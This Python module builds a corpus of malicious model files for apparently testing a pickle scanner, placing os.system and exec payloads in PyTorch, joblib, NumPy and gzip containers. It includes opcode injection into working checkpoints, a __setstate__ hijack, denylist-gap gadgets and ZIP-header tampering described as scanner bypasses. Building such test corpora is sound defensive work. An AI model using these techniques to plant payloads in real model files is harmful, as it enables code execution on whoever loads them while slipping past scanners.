"""Malicious samples produced with the real libraries and container formats.

Payloads are the same harmless marker-file commands as the hand-built ones.
What varies here is where the payload sits: inside a PyTorch archive, a legacy
PyTorch file, a joblib file, a NumPy object array, behind a compression
wrapper, inside a tampered ZIP, or under a misleading file extension.
"""

from __future__ import annotations

import gzip
import io
import os
import pickle
import struct
import warnings
import zipfile
from typing import Any

import joblib
import numpy as np
import torch
from sklearn.datasets import make_classification
from sklearn.linear_model import LogisticRegression

from . import asm as a
from .sample import PYCODE, SHELL, Sample


class _Payload:
    """Pickled by the standard pickler into a REDUCE of os.system."""

    def __reduce__(self) -> tuple[Any, tuple[str]]:
        return (os.system, (SHELL,))


_PREFIX = a.call(a.glob("os", "system"), a.uni(SHELL)) + a.POP


def _torch_bytes(obj: Any, **kwargs: Any) -> bytes:
    buf = io.BytesIO()
    torch.save(obj, buf, **kwargs)
    return buf.getvalue()


def _joblib_bytes(obj: Any, compress: Any = 0) -> bytes:
    buf = io.BytesIO()
    joblib.dump(obj, buf, compress=compress)
    return buf.getvalue()


def _net() -> Any:
    torch.manual_seed(0)
    return torch.nn.Sequential(torch.nn.Linear(12, 8), torch.nn.ReLU(), torch.nn.Linear(8, 2))


def _rezip(data: bytes, *, inject: bool = False, deflate: bool = False) -> bytes:
    """Rewrite a PyTorch archive, optionally prepending a payload to data.pkl."""
    out = io.BytesIO()
    with (
        zipfile.ZipFile(io.BytesIO(data)) as src,
        zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED if deflate else zipfile.ZIP_STORED) as dst,
    ):
        for info in src.infolist():
            content = src.read(info.filename)
            if inject and info.filename.endswith("data.pkl"):
                content = a.proto(2) + _PREFIX + content
            dst.writestr(info.filename, content)
    return out.getvalue()


def _patch_zip(
    data: bytes, *, zero_crc: bool = False, rename_local: bool = False, flag: int = 0
) -> bytes:
    """Tamper with ZIP headers the way the published scanner bypasses do."""
    buf = bytearray(data)
    pos = 0
    while True:  # local file headers
        pos = buf.find(b"PK\x03\x04", pos)
        if pos < 0:
            break
        nlen = struct.unpack_from("<H", buf, pos + 26)[0]
        name = bytes(buf[pos + 30 : pos + 30 + nlen])
        if zero_crc:
            struct.pack_into("<I", buf, pos + 14, 0)
        if flag:
            struct.pack_into("<H", buf, pos + 6, struct.unpack_from("<H", buf, pos + 6)[0] | flag)
        if rename_local and name.endswith(b"data.pkl"):
            buf[pos + 30 + nlen - 3 : pos + 30 + nlen] = b"bin"
        pos += 30 + nlen
    pos = 0
    while zero_crc:  # central directory headers
        pos = buf.find(b"PK\x01\x02", pos)
        if pos < 0:
            break
        struct.pack_into("<I", buf, pos + 16, 0)
        pos += 46
    return bytes(buf)


def _npy_with_descr(descr: str, payload: bytes) -> bytes:
    header = f"{{'descr': '{descr}', 'fortran_order': False, 'shape': (1,), }}"
    header = header + " " * (63 - (10 + len(header)) % 64) + "\n"
    return (
        b"\x93NUMPY\x01\x00" + struct.pack("<H", len(header)) + header.encode("latin-1") + payload
    )


def library_based() -> list[Sample]:
    warnings.simplefilter("ignore")
    x, y = make_classification(n_samples=200, n_features=12, random_state=0)
    model = LogisticRegression(max_iter=200).fit(x, y)
    net = _net()
    payload_zip = _torch_bytes(_Payload())
    raw_pickle = pickle.dumps(_Payload(), protocol=2)
    obj_array = np.array([_Payload()], dtype=object)

    def npy(arr: Any) -> bytes:
        buf = io.BytesIO()
        np.save(buf, arr, allow_pickle=True)
        return buf.getvalue()

    def npz(**arrays: Any) -> bytes:
        buf = io.BytesIO()
        np.savez(buf, **arrays)
        return buf.getvalue()

    hijack = (
        a.proto(2)
        + a.glob("sklearn.linear_model._base", "LinearRegression")
        + a.EMPTY_TUPLE
        + a.NEWOBJ
        + a.EMPTY_DICT
        + a.uni("__setstate__")
        + a.glob("os", "system")
        + a.SETITEM
        + a.BUILD
        + a.uni(SHELL)
        + a.BUILD
        + a.STOP
    )

    specs: list[tuple[str, str, str, str, str, bytes]] = [
        # name, loader, family, technique, source, data
        (
            "torch_zip_reduce.pt",
            "torch",
            "container",
            "torch.save of an object whose __reduce__ calls os.system",
            "cpython",
            payload_zip,
        ),
        (
            "torch_zip_checkpoint_payload.pt",
            "torch",
            "container",
            "real state_dict checkpoint with a payload object stored under one key",
            "cpython",
            _torch_bytes({"state_dict": net.state_dict(), "epoch": 3, "meta": _Payload()}),
        ),
        (
            "torch_legacy_payload.pt",
            "torch",
            "container",
            "legacy (non-zip) PyTorch file carrying the payload",
            "cpython",
            _torch_bytes(
                {"state_dict": net.state_dict(), "meta": _Payload()},
                _use_new_zipfile_serialization=False,
            ),
        ),
        (
            "torch_zip_injected.pt",
            "torch",
            "container",
            "payload opcodes prepended to data.pkl of a real state_dict archive; the model "
            "still loads and works",
            "trailofbits",
            _rezip(_torch_bytes(net.state_dict()), inject=True),
        ),
        (
            "torch_zip_deflated.pt",
            "torch",
            "container",
            "PyTorch archive rewritten with deflate-compressed members",
            "cpython",
            _rezip(payload_zip, deflate=True),
        ),
        (
            "torch_zip_crc_zeroed.pt",
            "torch",
            "zip-tampering",
            "PyTorch archive with every CRC-32 field zeroed (CVE-2025-10156)",
            "jfrog",
            _patch_zip(payload_zip, zero_crc=True),
        ),
        (
            "torch_zip_local_name_mismatch.pt",
            "torch",
            "zip-tampering",
            "file name in the local header differs from the central directory (CVE-2025-1944)",
            "sonatype",
            _patch_zip(payload_zip, rename_local=True),
        ),
        (
            "torch_zip_flag_bit_encrypted.pt",
            "torch",
            "zip-tampering",
            "'encrypted' general purpose flag bit set in the local headers of an archive "
            "that is not encrypted (flag bit tampering, CVE-2025-1945)",
            "sonatype",
            _patch_zip(payload_zip, flag=0x1),
        ),
        (
            "raw_pickle_as_pt.pt",
            "torch",
            "extension-mismatch",
            "plain pickle given a PyTorch extension (CVE-2025-10155): torch.load dispatches "
            "on content and unpickles it",
            "jfrog",
            raw_pickle,
        ),
        (
            "raw_pickle_as_bin.bin",
            "torch",
            "extension-mismatch",
            "plain pickle named .bin (CVE-2025-10155)",
            "jfrog",
            raw_pickle,
        ),
        (
            "raw_pickle_as_npy.npy",
            "numpy",
            "extension-mismatch",
            "plain pickle named .npy: numpy.load falls back to unpickling when the magic is absent",
            "cpython",
            raw_pickle,
        ),
        (
            "npy_object_payload.npy",
            "numpy",
            "container",
            "NumPy object array whose element reduces to os.system",
            "cpython",
            npy(obj_array),
        ),
        (
            "npz_object_payload.npz",
            "numpy",
            "container",
            "npz archive with one numeric array and one malicious object array",
            "cpython",
            npz(weights=np.ones((4, 4)), meta=obj_array),
        ),
        (
            "npy_descr_spelled_object.npy",
            "numpy",
            "container",
            "npy header declaring the dtype as 'object' instead of the usual '|O'",
            "cpython",
            _npy_with_descr("object", raw_pickle),
        ),
        (
            "joblib_payload.joblib",
            "joblib",
            "container",
            "joblib.dump of the payload object",
            "cpython",
            _joblib_bytes(_Payload()),
        ),
        (
            "joblib_payload_zlib.joblib",
            "joblib",
            "compression",
            "joblib file compressed with zlib",
            "cpython",
            _joblib_bytes(_Payload(), 3),
        ),
        (
            "joblib_payload_gzip.joblib",
            "joblib",
            "compression",
            "joblib file compressed with gzip",
            "cpython",
            _joblib_bytes(_Payload(), ("gzip", 3)),
        ),
        (
            "joblib_payload_bz2.joblib",
            "joblib",
            "compression",
            "joblib file compressed with bz2",
            "cpython",
            _joblib_bytes(_Payload(), ("bz2", 3)),
        ),
        (
            "joblib_payload_lzma.joblib",
            "joblib",
            "compression",
            "joblib file compressed with lzma",
            "cpython",
            _joblib_bytes(_Payload(), ("lzma", 3)),
        ),
        (
            "joblib_payload_xz.joblib",
            "joblib",
            "compression",
            "joblib file compressed with xz",
            "cpython",
            _joblib_bytes(_Payload(), ("xz", 3)),
        ),
        (
            "joblib_nested_object_array.joblib",
            "joblib",
            "container",
            "joblib file with a clean main pickle: the payload sits in the second pickle that "
            "joblib embeds after it for an object-dtype array",
            "cpython",
            _joblib_bytes({"weights": np.ones((4, 4)), "labels": obj_array}),
        ),
        (
            "joblib_nested_object_array_zlib.joblib",
            "joblib",
            "compression",
            "same nested object-array payload, zlib-compressed",
            "cpython",
            _joblib_bytes({"weights": np.ones((4, 4)), "labels": obj_array}, 3),
        ),
        (
            "gzip_wrapped_pickle.pkl.gz",
            "joblib",
            "compression",
            "plain malicious pickle inside gzip, as joblib.load accepts",
            "cpython",
            gzip.compress(raw_pickle, mtime=0),
        ),
        (
            "sklearn_model_injected.pkl",
            "pickle",
            "container",
            "payload opcodes prepended to the pickle of a real fitted LogisticRegression; the "
            "model still loads and predicts",
            "trailofbits",
            a.proto(2) + _PREFIX + pickle.dumps(model, protocol=4),
        ),
        (
            "sklearn_setstate_hijack.pkl",
            "pickle",
            "non-reduce",
            "BUILD plants __setstate__=os.system on a scikit-learn estimator instance and a "
            "second BUILD calls it; the only class constructed is a scikit-learn one",
            "cpython",
            hijack,
        ),
        (
            "gadget_numpy_runstring.pkl",
            "pickle",
            "denylist-gap",
            "numpy.testing._private.utils.runstring(source, {}): an exec wrapper inside a "
            "trusted ML library",
            "denylist",
            a.proto(2)
            + a.call(
                a.glob("numpy.testing._private.utils", "runstring"), a.uni(PYCODE), a.EMPTY_DICT
            )
            + a.STOP,
        ),
        (
            "dotted_torch_os.pkl",
            "pickle",
            "dotted-name",
            "STACK_GLOBAL ('torch', 'os.system'): os.system reached through the torch package",
            "cpython",
            a.proto(4) + a.call(a.stack_global("torch", "os.system"), a.short_uni(SHELL)) + a.STOP,
        ),
    ]
    return [
        Sample(f"mal_{name}", data, "malicious", loader, family, technique, source)
        for name, loader, family, technique, source, data in specs
    ]
